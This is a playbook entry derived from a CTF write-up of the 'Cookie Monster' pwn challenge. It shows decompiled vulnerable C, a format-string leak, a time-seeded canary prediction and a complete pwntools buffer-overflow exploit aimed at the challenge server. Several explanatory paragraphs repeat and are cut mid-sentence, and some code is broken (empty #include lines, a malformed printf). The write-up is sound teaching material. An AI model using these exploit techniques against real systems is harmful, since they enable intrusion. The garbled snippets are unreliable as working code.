# Cookie Monster

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D448F9D98E70556`
> Repository: apoirrier/CTFs-writeups
> Original path: Dawg2020/Pwn/CookieMonster.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/Dawg2020/Pwn/CookieMonster.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Dawg 2020
**Difficulty:** 

## Description

Hungry? nc ctf.umbccd.io 4200 Attached is the binary file.

## Concept

Reproduce the documented solution for Cookie Monster and recover the flag.

## Objective

Reproduce the documented solution for Cookie Monster and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/3 snippets parsed; none executed.

## Indicators

- Solution
- Synchronize with server
- Synchronize with server (command 2)
- Synchronize with server (command 3)

## Tools

netcat, python, pwntools, gdb, file, ghidra

## Phases

### exploitation: Solution

Let's reverse the binary with Ghidra. The main function prints a cookie monster, then calls the function conversation, which we will exploit. The function initialises the pseudo randomness with time, then creates a random value and saves it in local_cookie. It acts as a canary: at the end of the function, a check is performed in check_cookie, to ensure the value of the local variable (on the stack) has not been changed. After creating the cookie, we may enter 7 characters (one is used for \n), w

```c
void conversation(void)
{
  time_t tVar1;
  char buf [5];
  char name [8];
  uint local_cookie;
  
  tVar1 = time((time_t *)0x0);
  srand((uint)tVar1);
  saved_cookie = rand();
  local_cookie = saved_cookie;
  puts("\nOh hello there, what\'s your name?");
  fgets(name,8,stdin);
  printf("Hello, ");
  printf(name);
  puts("\nWould you like a cookie?");
  gets(buf);
  check_cookie((ulong)local_cookie);
  return;
}
```

**Expected:** we see a function flag, which displays the flag.

### analysis: Synchronize with server

The idea is the following: we connect to the server, at the same time we launch our own C program which prints the local time. Then we use the format string vulnerability to display the cookie, and then we perform a search on the server's time to find which time could yield to the chosen random number. This gives us the time difference between local machine and remote server. First, let's find the cookie value on the stack. Using gdb to debug the program locally, we see that the local_cookie var

```c
#include 
#include 

int main() {
  printf("%ld\n", time(NULL));
  return 0;
}
```

**Expected:** gives us the time difference between local machine and remote server.

### analysis: Synchronize with server (command 2)

The idea is the following: we connect to the server, at the same time we launch our own C program which prints the local time. Then we use the format string vulnerability to display the cookie, and then we perform a search on the server's time to find which time could yield to the chosen random number. This gives us the time difference between local machine and remote server. First, let's find the cookie value on the stack. Using gdb to debug the program locally, we see that the local_cookie var

```bash
gcc -o time time.c
```

**Expected:** gives us the time difference between local machine and remote server.

### analysis: Synchronize with server (command 3)

The idea is the following: we connect to the server, at the same time we launch our own C program which prints the local time. Then we use the format string vulnerability to display the cookie, and then we perform a search on the server's time to find which time could yield to the chosen random number. This gives us the time difference between local machine and remote server. First, let's find the cookie value on the stack. Using gdb to debug the program locally, we see that the local_cookie var

```python
from pwn import *
import os

sh = remote("ctf.umbccd.io", 4200)

os.system("./time")

print(sh.recvuntil("name?").decode())
sh.sendline("%9$p")
text = sh.recvuntil("cookie?").decode()
print(text)
```

**Expected:** gives us the time difference between local machine and remote server.

### exploitation: Complete exploit

This script performs the exploit: with rand.c the following file: Flag:

```python
from pwn import *

sh = remote("ctf.umbccd.io", 4200)

cookie = int(os.popen("./rand").read())

print(sh.recvuntil("name?").decode())
sh.sendline("%11$p")
text = sh.recvuntil("cookie?").decode()
print(text)
original_ret = text.split("\n")[1][7:]
original_ret = int(original_ret, 16)

print(hex(original_ret))
print(hex(cookie))

flag = original_ret - 0x19a

payload = b'0'*13 + p32(cookie) + b'aaaabbbb' + p64(flag)
sh.sendline(payload)
sh.interactive()
```

### exploitation: Complete exploit (command 2)

This script performs the exploit: with rand.c the following file: Flag:

```c
#include 
#include 
#include 

#define TIME_OFFSET {time_offset}

int main() {
  srand(time(NULL) + TIME_OFFSET);
  printf("%d"\n, rand());
  return 0;
}
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `Dawg2020/Pwn/CookieMonster.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/Dawg2020/Pwn/CookieMonster.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
